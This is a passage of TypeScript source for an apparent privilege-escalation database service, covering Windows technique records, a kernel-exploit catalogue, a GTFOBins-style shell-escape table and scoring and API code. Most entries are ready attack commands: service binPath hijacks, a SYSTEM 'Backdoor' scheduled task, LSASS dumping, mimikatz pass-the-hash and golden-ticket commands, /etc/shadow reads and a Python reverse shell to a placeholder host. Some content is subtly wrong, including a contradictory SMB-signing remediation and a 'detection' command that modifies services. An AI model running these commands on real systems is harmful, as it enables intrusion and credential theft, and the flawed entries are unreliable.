    remediation: "Keep Windows Update enabled. Apply security patches promptly within 72 hours of release. Use WSUS for enterprise control.",
    affectedVersions: ["All Windows versions"],
    references: ["https://github.com/rasta-mouse/Watson", "https://github.com/CCob/SweetSleep"],
    cvssScore: 9.8,
    complexity: "low"
  },

  // Service Misconfigurations
  {
    id: "WIN-SVC-010",
    name: "Weak Service Permissions",
    mitreTtp: "T1543.002",
    description: "Services with weak DACLs allowing non-admin users to start, stop, reconfigure, or change the service binary path.",
    category: "Service Misconfiguration",
    severity: "high",
    detectionCommands: [
      "sc qc <servicename> 2>nul",
      "accesschk.exe -qlc <servicename> 2>nul",
      "Get-CimInstance Win32_Service | ForEach-Object { $_.Name; $_.ChangeStartMode(); $_.Change() }"
    ],
    exploitationSteps: [
      "Enumerate services: sc query state= all",
      "Check permissions with accesschk or icacls",
      "If SERVICE_CHANGE_CONFIG available:",
      "  sc config <svc> binPath= \"cmd /c evil.exe\"",
      "  sc start <svc>",
      "If SERVICE_START available with weak binPath: modify binary"
    ],
    remediation: "Restrict service permissions. Follow least privilege for service accounts. Audit service DACLs regularly.",
    affectedVersions: ["All Windows versions"],
    cvssScore: 7.5,
    complexity: "low"
  },
  {
    id: "WIN-SVC-011",
    name: "Unprivileged Service Binary Overwrite",
    mitreTtp: "T1543.002",
    description: "Service executables with weak file permissions can be replaced by unprivileged users, achieving code execution as the service account (often SYSTEM).",
    category: "Service Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "icacls \"C:\\path\\to\\service.exe\" 2>nul",
      "Get-Acl \"C:\\path\\to\\service.exe\" | Format-List"
    ],
    exploitationSteps: [
      "Find service binary paths: wmic service get pathname,name,startname",
      "Check file permissions: icacls <binary>",
      "If writable: replace with malicious executable",
      "Restart service: sc stop <svc> && sc start <svc>",
      "Alternative: use move/replace if delete permission exists"
    ],
    remediation: "Secure service binary permissions. Only SYSTEM/Administrators should have write access. Use %ProgramFiles% for service binaries.",
    affectedVersions: ["All Windows versions"],
    cvssScore: 8.8,
    complexity: "low"
  },

  // Pass-the-Hash/Ticket
  {
    id: "WIN-PTH-014",
    name: "Pass-the-Hash Attack",
    mitreTtp: "T1550.002",
    description: "Using captured NTLM hashes to authenticate to remote systems without knowing plaintext password. Enables lateral movement and potential domain escalation.",
    category: "Credential Reuse",
    severity: "critical",
    detectionCommands: [
      "sekurlsa::logonpasswords 2>nul (mimikatz)",
      "procdump -ma lsass.exe lsass.dmp",
      "net session 2>nul"
    ],
    exploitationSteps: [
      "Dump LSASS memory (mimikatz, procdump, comsvcs.dll dump technique)",
      "Extract NTLM hashes from memory dump offline",
      "Use hash for authentication:",
      "  - psexec -hashes <hash> admin@target",
      "  - mimikatz: sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash>",
      "  - crackmapexec --hashes <hash>",
      "Move laterally to find higher-value targets"
    ],
    remediation: "Enable Protected Users group. Use LAPS. Block SMB signing requirements. Enable Defender Credential Guard. Implement SMB signing.",
    affectedVersions: ["All Windows versions with NTLM"],
    references: ["https://www.microsoft.com/security/blog/2014/07/31/new-security-defenses-against-pass-the-hash-pth-attacks/"],
    cvssScore: 9.0,
    complexity: "medium",
    prerequisites: ["NTLM hash of privileged account"]
  },
  {
    id: "WIN-PTK-015",
    name: "Pass-the-Ticket / Golden Ticket",
    mitreTtp: "T1558.001",
    description: "Forging Kerberos tickets (Golden/Silver) to gain unauthorized access to domain resources. Requires KRBTGT hash for Golden Tickets.",
    category: "Credential Reuse",
    severity: "critical",
    detectionCommands: [
      "klist 2>nul",
      "mimikatz # kerberos::list",
      "dsquery server -has_fsmo role:pdc 2>nul"
    ],
    exploitationSteps: [
      "Obtain KRBTGT hash (requires domain compromise - DCSync or DC takeover)",
      "Create Golden Ticket with 10+ year validity:",
      "  kerberos::golden /domain:<domain> /sid:<sid> /krbtgt:<hash> /user:<admin>",
      "Inject ticket into current session: kerberos::ptt <ticket>",
      "Access domain resources as domain admin freely",
      "Silver tickets for specific service compromise"
    ],
    remediation: "Protect domain controllers. Detect abnormal ticket lifetimes (>10hrs). Rotate KRBTGT password twice to invalidate existing golden tickets. Enable AES-only Kerberos.",
    affectedVersions: ["All Active Directory domains"],
    references: ["https://adsecurity.org/?p=1514"],
    cvssScore: 10.0,
    complexity: "high",
    prerequisites: ["KRBTGT hash (domain compromise)", "Domain SID"]
  },

  // UAC Bypass
  {
    id: "WIN-UAC-016",
    name: "UAC Bypass",
    mitreTtp: "T1548.002",
    description: "Bypassing User Account Control prompts to elevate privileges without user consent or notification. Many variants abusing auto-elevating binaries.",
    category: "UAC Bypass",
    severity: "high",
    detectionCommands: [
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA 2>nul",
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v ConsentPromptBehaviorAdmin 2>nul",
      "whoami /groups | findstr S-1-16-12288"
    ],
    exploitationSteps: [
      "Check UAC level (Prompt for consent = bypassable)",
      "Choose UAC bypass method based on OS:",
      "  - DLL hijacking auto-elevating programs (eventvwr, compmgmt)",
      "  - Disk Cleanup fodbhost.dll hijack",
      "  - ComputerDefaults.exe edge case",
      "  - Various other signed binary abuses",
      "Tools: UACME, Bypass-UAC"
    ],
    remediation: "Set UAC to 'Always Notify'. Keep system updated. Run as standard user. Monitor for suspicious child processes of auto-elevating binaries.",
    affectedVersions: ["Windows Vista - Windows 11"],
    references: ["https://github.com/hfiref0x/UACME"],
    cvssScore: 7.0,
    complexity: "medium"
  },

  // Scheduled Task Manipulation
  {
    id: "WIN-SCHT-019",
    name: "Scheduled Task Manipulation",
    mitreTtp: "T1053.005",
    description: "Modifying scheduled tasks or creating new ones that run with elevated privileges. Tasks can run as SYSTEM or other privileged accounts.",
    category: "Scheduled Tasks",
    severity: "high",
    detectionCommands: [
      "schtasks /query /fo LIST /v 2>nul",
      "Get-ScheduledTask | Where-Object {$_.TaskPath -notlike '\\Microsoft\\*'}"
    ],
    exploitationSteps: [
      "Enumerate scheduled tasks with schtasks /query /v",
      "Check task permissions and run context (RunAs)",
      "If modifiable: change action to malicious command",
      "Create new task with highest privileges if able:",
      "  schasks /create /tn \"Backdoor\" /tr \"cmd /c evil.bat\" /sc ONLOGON /ru SYSTEM /rl HIGHEST",
      "Alternative: modify existing task command arguments"
    ],
    remediation: "Restrict task modification permissions. Use service accounts with minimum privileges. Monitor task changes via Event Log 140.",
    affectedVersions: ["Windows XP+"],
    cvssScore: 7.5,
    complexity: "low"
  }
];

// ============================================================================
// KERNEL EXPLOIT DATABASE
// ============================================================================

const kernelExploitDatabase: KernelExploit[] = [
  // Linux Kernel Exploits
  {
    cveId: "CVE-2016-5195",
    name: "Dirty COW",
    os: "linux",
    affectedVersions: [{ pattern: /Linux \d+\.\d+\.\d+-.*<(4\.8\.3|4\.7\.9|4\.4\.26)/ }],
    description: "Race condition in copy-on-write mechanism in Linux kernel's memory subsystem allows local users to gain write access to read-only memory pages and escalate privileges.",
    severity: "critical",
    mitigation: "Update kernel to patched version (4.8.3+, 4.7.9+, 4.4.26+)",
    cvssScore: 7.0,
    publishDate: "2016-10-17",
    exploitDbId: 40847
  },
  {
    cveId: "CVE-2021-4034",
    name: "PwnKit (polkit pkexec)",
    os: "linux",
    affectedVersions: [{ pattern: /polkit/i }],
    description: "polkit's pkexec does not properly validate invocation arguments, allowing local users to spawn a root shell by creating environment variables.",
    severity: "critical",
    mitigation: "Update polkit to 0.105-26+",
    cvssScore: 7.8,
    publishDate: "2022-01-25"
  },
  {
    cveId: "CVE-2022-0847",
    name: "Dirty Pipe",
    os: "linux",
    affectedVersions: [{ pattern: /Linux (5\.8|5\.[89]|5\.1[0-5])\./ }],
    description: "Kernel pipe buffer uninitialized memory leak allows overwriting data in arbitrary read-only files.",
    severity: "critical",
    mitigation: "Update to kernel 5.16.11+, 5.15.25+, or 5.10.102+",
    cvssScore: 7.8,
    publishDate: "2022-03-01"
  },
  {
    cveId: "CVE-2023-2640",
    name: "Ubuntu OverlayFS LPE",
    os: "linux",
    affectedVersions: [{ pattern: /Ubuntu.*(22\.04|20\.04|23\.04)/i }],
    description: "Ubuntu-specific overlayfs vulnerability combined with netfilter rules allows local privilege escalation.",
    severity: "critical",
    mitigation: "Apply Ubuntu security updates USN-6024-1",
    cvssScore: 7.8,
    publishDate: "2023-07-20"
  },
  // Windows Kernel Exploits
  {
    cveId: "CVE-2021-1675",
    name: "PrintNightmare",
    os: "windows",
    affectedVersions: [{ pattern: /Windows (Server 2008|7|8|10|11|Server 201[2-9]|Server 202)/i }],
    description: "Windows Print Spooler service improperly allows remote code execution and local privilege elevation via crafted print driver installation.",
    severity: "critical",
    mitigation: "Install KB5005030+. Disable Print Spooler if not needed.",
    cvssScore: 8.8,
    publishDate: "2021-06-29",
    exploitDbId: 50374
  },
  {
    cveId: "CVE-2021-36934",
    name: "HiveNightmare (SeriousSAM)",
    os: "windows",
    affectedVersions: [{ pattern: /Windows 10 (20H1|20H2|21H1|21H2)/i }],
    description: "Overly permissive ACLs on SAM, SYSTEM, SECURITY registry hives allow extraction of credential hashes.",
    severity: "critical",
    mitigation: "Install KB5005101+. Fix ACLs with icacls.",
    cvssScore: 8.8,
    publishDate: "2021-07-13"
  },
  {
    cveId: "CVE-2020-0787",
    name: "BITS EoP",
    os: "windows",
    affectedVersions: [{ pattern: /Windows 10 < 1903/i }, { pattern: /Windows Server 201[69]/i }],
    description: "BITS Background Intelligent Transfer Service improper access control allows file creation as SYSTEM.",
    severity: "high",
    mitigation: "Install May 2020 security update KB4552099+",
    cvssScore: 7.8,
    publishDate: "2020-05-12"
  },
  {
    cveId: "CVE-2019-1388",
    name: "Certificate UAC Bypass",
    os: "windows",
    affectedVersions: [{ pattern: /Windows 10 < 1903/i }, { pattern: /Windows Server 201[69]/i }],
    description: "Windows certificate dialog allows command execution as SYSTEM through wizard flow abuse.",
    severity: "high",
    mitigation: "Install December 2019 security updates",
    cvssScore: 7.8,
    publishDate: "2019-12-10"
  },
  {
    cveId: "CVE-2022-21882",
    name: "Win32k Callback Menu UAF",
    os: "windows",
    affectedVersions: [{ pattern: /Windows (10|11|Server 201[6-9]|Server 202)/i }],
    description: "Win32k window callback menu use-after-free vulnerability allows local privilege escalation.",
    severity: "critical",
    mitigation: "Install January 2022 security updates",
    cvssScore: 7.8,
    publishDate: "2022-01-11"
  },
  // macOS Kernel Exploits
  {
    cveId: "CVE-2023-28206",
    name: "macOS IOKit UAF",
    os: "macos",
    affectedVersions: [{ pattern: /macOS (Monterey 12\.[0-6]|Ventura 13\.[0-4])/i }],
    description: "Use-after-free in AppleAVD driver IOKit extension allows applications to execute arbitrary code with kernel privileges.",
    severity: "critical",
    mitigation: "Update macOS to Monterey 12.6.7+ or Ventura 13.4.1+",
    cvssScore: 7.8,
    publishDate: "2023-07-24"
  },
  {
    cveId: "CVE-2023-32434",
    name: "macOS XNU UAF",
    os: "macos",
    affectedVersions: [{ pattern: /macOS < 13\.5/i }],
    description: "XNU kernel use-after-free vulnerability allowing apps to execute arbitrary code with kernel privileges.",
    severity: "critical",
    mitigation: "Update macOS to 13.5+",
    cvssScore: 7.8,
    publishDate: "2023-07-24"
  },
  {
    cveId: "CVE-2023-41993",
    name: "macOS GPU Driver Corruption",
    os: "macos",
    affectedVersions: [{ pattern: /macOS (Sonoma 14\.[01]|Ventura 13\.[0-6])/i }],
    description: "Memory corruption in AppleGPU drivers may allow arbitrary code execution with kernel privileges.",
    severity: "critical",
    mitigation: "Update macOS to Sonoma 14.1+ or Ventura 13.6.1+",
    cvssScore: 7.8,
    publishDate: "2023-09-26"
  }
];

// ============================================================================
// GTFOBINS DATABASE
// ============================================================================

const gtfobinDatabase: GTFOBinEntry[] = [
  {
    binary: "find",
    description: "Search for files in directory hierarchy",
    functions: [
      { function: "SUID Shell", description: "Execute shell via -exec", code: "find . -exec /bin/sh -p \\; -quit" },
      { function: "SUDO Shell", description: "Execute shell as root", code: "sudo find . -exec /bin/sh -p \\; -quit" },
      { function: "File Read", description: "Read file contents", code: "find /etc/shadow -exec cat {} \\;" },
      { function: "File Write", description: "Write to file", code: "find / -exec sh -c 'echo DATA > file' \\;" }
    ],
    suidExamples: ["find . -exec whoami \\;", "find / -name '*.conf' -exec cat {} \\;"],
    sudoExamples: ["sudo find /etc -exec cat {} \\;", "sudo find / -writable -exec sh {} \\;"]
  },
  {
    binary: "vim",
    description: "Vi IMproved text editor",
    functions: [
      { function: "SUID Shell", description: "Execute shell from vim", code: "vim -c ':!/bin/sh'" },
      { function: "SUDO Shell", description: "Root shell via vim", code: "sudo vim -c ':!/bin/sh'" },
      { function: "File Read", description: "Read restricted file", code: "vim /etc/shadow" },
      { function: "Command Mode", description: "Vim command mode execution", code: ":!bash" }
    ],
    suidExamples: ["vim -c ':!/bin/sh' /dev/null", "vim -es ':!ls'"],
    sudoExamples: ["sudo vim -c ':!/bin/sh'", "sudo vim -es ':!whoami'"]
  },
  {
    binary: "python",
    description: "Python interpreter",
    functions: [
      { function: "SUID Shell", description: "Spawn shell via os module", code: "python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'" },
      { function: "SUDO Shell", description: "Root shell via python", code: "sudo python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'" },
      { function: "File Read", description: "Read any file", code: "python -c 'print(open(\"/etc/shadow\").read())'" },
      { function: "File Write", description: "Write to file", code: "python -c 'open(\"/etc/crontab\",\"w\").write(\"* * * * * root script\")'" },
      { function: "Reverse Shell", description: "Connect back to attacker", code: "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"IP\",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'" }
    ],
    suidExamples: ["python3 -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"],
    sudoExamples: ["sudo python -c 'import os; os.system(\"/bin/bash\")'"]
  },
  {
    binary: "perl",
    description: "Practical Extraction and Report Language",
    functions: [
      { function: "SUID Shell", description: "Exec shell via perl", code: "perl -e 'exec \"/bin/sh\";'" },
      { function: "SUDO Shell", description: "Root shell via perl", code: "sudo perl -e 'exec \"/bin/sh -p\";'" },
      { function: "File Read", description: "Read file", code: "perl -e 'print do {local $/; open FH,\"<\",\"/etc/shadow\"; <FH>}'" },
      { function: "EXEC", description: "Execute command", code: "perl -e 'exec(\"whoami\")'" }
    ],
    suidExamples: ["perl -e 'exec \"/bin/sh\";'"],
    sudoExamples: ["sudo perl -e 'exec \"/bin/bash\";'"]
  },
  {
    binary: "bash",
    description: "Bourne Again Shell",
    functions: [
      { function: "SUID Shell", description: "Privileged shell if -p works", code: "./bash -p" },
      { function: "SUDO Shell", description: "Root shell", code: "sudo bash" },
      { function: "Environment", description: "Shell with environment", code: "env bash" }
    ],
    suidExamples: ["./bash -p", "bash -p -c id"],
    sudoExamples: ["sudo bash", "sudo -i bash"]
  },
  {
    binary: "less",
    description: "File pager",
    functions: [
      { function: "SUID Shell", description: "Shell from less", code: "less /etc/passwd \\n !sh" },
      { function: "SUDO Shell", description: "Root shell via less", code: "sudo less /etc/shadow \\n !sh" },
      { function: "File Read", description: "Read files", code: "less /etc/shadow" }
    ],
    suidExamples: ["less /etc/passwd \\n !sh"],
    sudoExamples: ["sudo less /etc/shadow \\n !sh"]
  },
  {
    binary: "awk",
    description: "Pattern scanning language",
    functions: [
      { function: "SUDO Shell", description: "Root shell via awk", code: "sudo awk 'BEGIN {system(\"/bin/sh\")}'" },
      { function: "EXEC", description: "Execute command", code: "awk 'BEGIN {system(\"id\")}'" }
    ],
    suidExamples: [],
    sudoExamples: ["sudo awk 'BEGIN {system(\"/bin/sh\")}'"]
  },
  {
    binary: "tar",
    description: "Archive utility",
    functions: [
      { function: "SUDO Shell", description: "Shell via checkpoint", code: "sudo tar cf /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh" },
      { function: "File Write", description: "Write files anywhere", code: "sudo tar --checkpoint=1 --checkpoint-action='exec=sh' cf /dev/null" }
    ],
    suidExamples: [],
    sudoExamples: ["sudo tar cf /dev/null --checkpoint=1 --checkpoint-action=exec=sh"]
  },
  {
    binary: "nano",
    description: "Text editor",
    functions: [
      { function: "SUDO Shell", description: "Shell from nano", code: "sudo nano \\n ^R ^X (then enter command)" }
    ],
    suidExamples: [],
    sudoExamples: ["sudo nano \\n ^R^X (enter command)"]
  },
  {
    binary: "cp",
    description: "Copy utility",
    functions: [
      { function: "SUDO Read", description: "Copy protected files", code: "sudo cp /etc/shadow /tmp/" },
      { function: "SUDO Write", description: "Write to protected locations", code: "sudo cp backdoor /usr/local/bin/" }
    ],
    suidExamples: [],
    sudoExamples: ["sudo cp /etc/shadow /tmp/readable"]
  },
  {
    binary: "git",
    description: "Version control",
    functions: [
      { function: "SUDO Shell", description: "Shell via git help", code: "sudo git help config \\n !/bin/sh" },
      { function: "SUID Shell", description: "Shell via git", code: "git help config \\n !/bin/sh" }
    ],
    suidExamples: ["git help config \\n !sh"],
    sudoExamples: ["sudo git help config \\n !sh"]
  },
  {
    binary: "ftp",
    description: "FTP client",
    functions: [
      { function: "Shell", description: "Shell from ftp", code: "ftp \\n !/bin/sh" }
    ],
    suidExamples: ["ftp \\n !sh"],
    sudoExamples: []
  },
  {
    binary: "zip",
    description: "Compression utility",
    functions: [
      { function: "SUDO Shell", description: "Shell via zip", code: "sudo zip /tmp/out.zip -T -TT '/bin/sh #'" }
    ],
    suidExamples: [],
    sudoExamples: ["sudo zip /tmp/out.zip -T -TT '#!/bin/sh'"]
  }
];

// ============================================================================
// ALGORITHMIC MATCHING ENGINE
// ============================================================================

/**
 * Calculate match confidence between system info and technique
 * Enhanced with multi-factor evidence analysis
 */
function calculateMatchConfidence(technique: PrivescTechnique, evidence: Record<string, unknown>): number {
  let confidence = 25; // Base confidence (lower base to require stronger evidence)
  
  // Convert evidence to searchable string
  const evidenceStr = JSON.stringify(evidence).toLowerCase();
  const descLower = technique.description.toLowerCase();
  const categoryLower = technique.category.toLowerCase();
  
  // Category-specific evidence matching with weighted boosts
  
  // SUID/GUID binary detection
  if (categoryLower.includes('suid') || categoryLower.includes('guid')) {
    const suidPatterns = ['suid', '-r-s', '-r-sr', 'setuid', 'setgid', '4755', '2755'];
    const suidMatches = suidPatterns.filter(p => evidenceStr.includes(p)).length;
    confidence += Math.min(50, suidMatches * 15); // +15 per match, max +50
    
    // Check for specific known exploitable binaries
    const exploitableBins = ['find', 'vim', 'nano', 'bash', 'python', 'perl', 'less', 'more', 'awk', 'tar', 'git'];
    for (const bin of exploitableBins) {
      if (evidenceStr.includes(bin)) {
        confidence += 10;
        break; // Only count once for any exploitable binary
      }
    }
  }
  
  // Cron job detection
  if (categoryLower.includes('cron')) {
    const cronPatterns = ['cron', 'crontab', '/etc/cron', 'scheduled task', 'task scheduler'];
    const cronMatches = cronPatterns.filter(p => evidenceStr.includes(p)).length;
    confidence += Math.min(40, cronMatches * 12);
    
    // Check for writable cron indicators
    if (evidenceStr.includes('writable') && evidenceStr.includes('cron')) {
      confidence += 15;
    }
  }

  // Sudo configuration detection
  if (categoryLower.includes('sudo')) {
    const sudoPatterns = ['nopasswd', 'sudoers', '(all)', 'passwordless', '!requiretty'];
    const sudoMatches = sudoPatterns.filter(p => evidenceStr.includes(p)).length;
    confidence += Math.min(55, sudoMatches * 14); // NOPASSWD is very significant
    
    // Wildcard detection in sudo rules
    if (evidenceStr.includes('*') && evidenceStr.includes('sudo')) {
      confidence += 10;
    }
  }

  // Kernel exploit detection
  if (categoryLower.includes('kernel')) {
    const kernelPatterns = ['kernel', 'uname', 'linux version', 'dmesg', '/proc/version'];
    const kernelMatches = kernelPatterns.filter(p => evidenceStr.includes(p)).length;
    confidence += Math.min(35, kernelMatches * 10);
    
    // Version string presence significantly increases confidence
    if (evidence.versionInfo || evidence.kernelVersion) {
      confidence += 20;
    }
  }
  
  // Capabilities detection
  if (categoryLower.includes('cap')) {
    const capPatterns = ['cap_sys_admin', 'cap_dac_read_search', 'getcap', 'capability'];
    const capMatches = capPatterns.filter(p => evidenceStr.includes(p)).length;
    confidence += Math.min(45, capMatches * 12);
  }
  
  // Docker/Container detection
  if (categoryLower.includes('docker') || categoryLower.includes('container')) {
    const containerPatterns = ['docker.sock', 'privileged', 'docker.sock', 'kubernetes', 'kubelet'];
    const containerMatches = containerPatterns.filter(p => evidenceStr.includes(p)).length;
    confidence += Math.min(50, containerMatches * 13);
  }
  
  // NFS detection
  if (categoryLower.includes('nfs')) {
    const nfsPatterns = ['no_root_squash', 'nfs', 'showmount', 'exportfs'];
    const nfsMatches = nfsPatterns.filter(p => evidenceStr.includes(p)).length;
    confidence += Math.min(40, nfsMatches * 12);
  }

  // Complexity adjustments
  switch (technique.complexity) {
    case 'low': confidence += 12; break;   // Low complexity = boost (easier to exploit)
    case 'medium': confidence += 3; break;  // Medium = small boost
    case 'high': confidence -= 8; break;   // High complexity = reduce (harder to exploit)
  }
  
  // Prerequisites check - reduce confidence if prerequisites not met
  if (technique.prerequisites && technique.prerequisites.length > 0) {
    const prereqsMet = technique.prerequisites.filter(p => 
      evidenceStr.includes(p.toLowerCase())
    ).length;
    const prereqRatio = prereqsMet / technique.prerequisites.length;
    
    if (prereqRatio < 0.5) {
      confidence -= 15; // Significant reduction if most prerequisites unmet
    } else if (prereqRatio < 1.0) {
      confidence -= 5; // Small reduction if some prerequisites unmet
    }
  }

  return Math.min(100, Math.max(5, confidence));
}

/**
 * Find matching techniques for given OS type
 */
function findTechniquesByOS(osType: string): PrivescTechnique[] {
  const normalizedOS = osType.toLowerCase();
  
  if (normalizedOS.includes('win')) {
    return [...windowsPrivescDatabase];
  } else if (normalizedOS.includes('mac') || normalizedOS.includes('darwin')) {
    // Return generic Unix techniques plus macOS-specific
    return linuxPrivescDatabase.filter(t => 
      ['SUID/GUID', 'Cron', 'Capabilities', 'Kernel', 'PATH'].some(c => 
        t.category.includes(c)
      )
    );
  }
  
  return [...linuxPrivescDatabase];
}

/**
 * Find kernel exploits matching version info
 */
function findKernelExploits(versionInfo: string, osType: string): KernelExploit[] {
  const normalizedOS = osType.toLowerCase();
  const matches: KernelExploit[] = [];

  for (const exploit of kernelExploitDatabase) {
    // Filter by OS
    if ((normalizedOS.includes('win') && exploit.os !== 'windows') ||
        (!normalizedOS.includes('win') && exploit.os === 'windows')) {
      continue;
    }
    
    // Check version patterns
    for (const vp of exploit.affectedVersions) {
      if (vp.pattern.test(versionInfo)) {
        matches.push(exploit);
        break;
      }
    }
  }

  return matches;
}

/**
 * Find GTFOBins entry by binary name
 */
function findGTFOBin(binaryName: string): GTFOBinEntry | undefined {
  return gtfobinDatabase.find(entry => 
    entry.binary === binaryName.toLowerCase() ||
    binaryName.toLowerCase().includes(entry.binary)
  );
}

/**
 * Generate comprehensive scan result
 */
function generateScanResult(target: string, osType: string, evidence?: Record<string, unknown>): ScanResult {
  const timestamp = new Date().toISOString();
  const findings: Finding[] = [];
  
  // Get applicable techniques
  const techniques = findTechniquesByOS(osType);
  
  // Generate findings based on techniques
  for (const technique of techniques) {
    const confidence = evidence ? calculateMatchConfidence(technique, evidence) : 50;
    
    // Determine status based on confidence
    let status: Finding['status'] = 'unknown';
    if (confidence >= 80) status = 'vulnerable';
    else if (confidence >= 50) status = 'potential';
    else if (confidence >= 20) status = 'safe';

    findings.push({
      id: `${technique.id}-${Date.now()}`,
      technique,
      status,
      details: `Analysis of ${technique.name} against ${target}`,
      confidence
    });
  }

  // Add kernel exploit findings if version info provided
  if (evidence?.versionInfo) {
    const exploits = findKernelExploits(String(evidence.versionInfo), osType);
    for (const exploit of exploits) {
      findings.push({
        id: `KERNEL-${exploit.cveId}`,
        technique: {
          id: `KERNEL-${exploit.cveId}`,
          name: exploit.name,
          mitreTtp: "T1068",
          description: exploit.description,
          category: "Kernel Exploit",
          severity: exploit.severity as PrivescTechnique['severity'],
          detectionCommands: [`uname -a`, `cat /proc/version`],
          exploitationSteps: [exploit.mitigation],
          remediation: exploit.mitigation,
          affectedVersions: [],
          references: [`https://nvd.nist.gov/vuln/detail/${exploit.cveId}`],
          cvssScore: exploit.cvssScore
        },
        status: 'potential',
        details: `Kernel version may be vulnerable to ${exploit.name}`,
        confidence: 70
      });
    }
  }

  // Build summary
  const summary = {
    total: findings.length,
    critical: findings.filter(f => f.technique.severity === 'critical').length,
    high: findings.filter(f => f.technique.severity === 'high').length,
    medium: findings.filter(f => f.technique.severity === 'medium').length,
    low: findings.filter(f => f.technique.severity === 'low').length,
    info: findings.filter(f => f.technique.severity === 'info').length
  };

  // Calculate risk score
  const riskScore = calculateRiskScore(findings);

  return { timestamp, target, findings, summary, riskScore };
}

/**
 * Calculate overall risk score from findings using CVSS-weighted algorithm
 * Incorporates exploitability metrics and environmental factors
 */
function calculateRiskScore(findings: Finding[]): number {
  // CVSS v3.1 aligned severity weights
  const cvssWeights: Record<string, number> = {
    critical: 10,   // CVSS 9.0-10.0
    high: 7.5,      // CVSS 7.0-8.9
    medium: 5.0,    // CVSS 4.0-6.9
    low: 2.5,       // CVSS 0.1-3.9
    info: 0         // Informational only
  };
  
  // Attack complexity modifier (from technique metadata)
  const complexityModifier: Record<string, number> = {
    'low': 1.0,     // Low complexity = full weight
    'medium': 0.85, // Medium complexity = slight reduction
    'high': 0.6     // High complexity = significant reduction
  };

  let weightedSum = 0;
  let totalConfidenceWeight = 0;
  let criticalCount = 0;
  let vulnerableCount = 0;

  for (const finding of findings) {
    const baseScore = cvssWeights[finding.technique.severity] || 0;
    const confidenceMultiplier = finding.confidence / 100;
    
    // Apply complexity adjustment if available
    let complexityFactor = 1.0;
    if (finding.technique.complexity) {
      complexityFactor = complexityModifier[finding.technique.complexity] || 0.85;
    }
    
    // Apply explicit CVSS score if available (more accurate than severity label)
    const effectiveScore = finding.technique.cvssScore
      ? (finding.technique.cvssScore / 10) * 10  // Normalize to our scale
      : baseScore * complexityFactor;
    
    weightedSum += effectiveScore * confidenceMultiplier;
    totalConfidenceWeight += confidenceMultiplier;
    
    // Track statistics for bonus calculations
    if (finding.technique.severity === 'critical') criticalCount++;
    if (finding.status === 'vulnerable') vulnerableCount++;
  }

  // Calculate base average score
  const avgScore = totalConfidenceWeight > 0 ? weightedSum / totalConfidenceWeight : 0;
  
  // Severity concentration bonus (multiple criticals = higher risk)
  const concentrationBonus = Math.min(20, (criticalCount * 4));
  
  // Vulnerability confirmation bonus (confirmed vulns increase risk)
  const vulnerabilityBonus = Math.min(10, vulnerableCount * 2);
  
  // Final score calculation with all factors
  const rawScore = avgScore + concentrationBonus + vulnerabilityBonus;
  const finalScore = Math.min(100, Math.round(rawScore));
  
  return Math.max(0, finalScore);
}

// ============================================================================
// HTTP SERVER WITH API ENDPOINTS
// ============================================================================

const server = serve({
  port: PORT,
  async fetch(request: Request): Promise<Response> {
    const url = new URL(request.url);
    const path = url.pathname;

    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (request.method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // Health endpoint
      if (path === '/' || path === '/health') {
        return Response.json({
          status: 'ok',
          service: 'privesc-db',
          port: PORT,
          timestamp: new Date().toISOString(),
          statistics: {
            linuxTechniques: linuxPrivescDatabase.length,
            windowsTechniques: windowsPrivescDatabase.length,
            kernelExploits: kernelExploitDatabase.length,
            gtfobinEntries: gtfobinDatabase.length
          }
        }, { headers: corsHeaders });
      }

      // Get all techniques
      if (path === '/api/techniques') {
        const osFilter = url.searchParams.get('os');
        const categoryFilter = url.searchParams.get('category');
        const severityFilter = url.searchParams.get('severity');

        let techniques = [...linuxPrivescDatabase, ...windowsPrivescDatabase];

        if (osFilter) {
          const os = osFilter.toLowerCase();
          techniques = techniques.filter(t => {
            if (os.includes('win')) return windowsPrivescDatabase.includes(t);
            return linuxPrivescDatabase.includes(t);
          });
        }

        if (categoryFilter) {
          techniques = techniques.filter(t => 
            t.category.toLowerCase().includes(categoryFilter.toLowerCase())
          );
        }

        if (severityFilter) {
          techniques = techniques.filter(t => t.severity === severityFilter);
        }

        return Response.json({
          count: techniques.length,
          techniques: techniques.map(t => ({
            id: t.id,
            name: t.name,
            mitreTtp: t.mitreTtp,
            category: t.category,
            severity: t.severity,
            cvssScore: t.cvssScore,
            complexity: t.complexity,
            description: t.description.substring(0, 200) + '...'
          }))
        }, { headers: corsHeaders });
      }

      // Get single technique
      if (path.startsWith('/api/techniques/')) {
        const techniqueId = path.split('/')[3];
        
        if (!techniqueId) {
          return Response.json({ error: 'Technique ID required' }, { status: 400, headers: corsHeaders });
        }

        const technique = [...linuxPrivescDatabase, ...windowsPrivescDatabase]
          .find(t => t.id === techniqueId);

        if (!technique) {
          return Response.json({ error: 'Technique not found' }, { status: 404, headers: corsHeaders });
        }

        return Response.json(technique, { headers: corsHeaders });
      }

      // Get kernel exploits
      if (path === '/api/exploits') {
        const osFilter = url.searchParams.get('os');
        let exploits = [...kernelExploitDatabase];

        if (osFilter) {
          const os = osFilter.toLowerCase();
          exploits = exploits.filter(e => e.os === (os.includes('win') ? 'windows' : os.includes('mac') ? 'macos' : 'linux'));
        }

        return Response.json({
          count: exploits.length,
          exploits: exploits.map(e => ({
            cveId: e.cveId,
            name: e.name,
            os: e.os,
            severity: e.severity,
            cvssScore: e.cvssScore,
            publishDate: e.publishDate,
            description: e.description.substring(0, 200)
          }))
        }, { headers: corsHeaders });
      }

      // Get GTFOBins
      if (path === '/api/gtfobins') {
        const search = url.searchParams.get('search');
